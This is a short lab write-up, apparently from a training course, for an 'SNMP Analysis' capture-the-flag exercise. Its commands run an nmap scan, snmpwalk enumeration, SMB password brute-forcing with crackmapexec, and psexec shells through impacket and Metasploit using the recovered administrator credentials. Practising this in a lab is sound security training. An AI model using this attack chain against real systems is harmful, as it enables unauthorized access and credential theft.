# SNMP Analysis

## Lab Environment

In this lab environment, the user will get access to a Kali GUI instance. An instance of the vulnerable service can be accessed using the tools installed on Kali at \[http://demo.ine.local]

**Objective:** Exploit the target to gain the shell and find the flag!

## Tools

The best tools for this lab are:

* Nmap
* Metasploit Framework
* snmpwalk
* Hydra

## Writeup

```sh
nmap -sU -p 161 -sSVC  demo.ine.local
```

<figure><img src="../../../../.gitbook/assets/image (79).png" alt=""><figcaption></figcaption></figure>

```sh
snmpwalk -v2c -c public demo.ine.local
```

<figure><img src="../../../../.gitbook/assets/image (80).png" alt=""><figcaption></figcaption></figure>

```sh
crackmapexec smb demo.ine.local -u users.txt -p /usr/share/wordlists/metasploit/unix_passwords.txt --continue-on-success | grep "+"
```

<figure><img src="../../../../.gitbook/assets/image (81).png" alt=""><figcaption></figcaption></figure>

```sh
impacket-psexec AttackDefense/administrator:elizabeth@demo.ine.local

msfconsole
use exploit/windows/smb/psexec
set rhosts demo.ine.local
set smbuser administrator
set smbpass elizabeth
run
```

<figure><img src="../../../../.gitbook/assets/image (82).png" alt=""><figcaption></figcaption></figure>
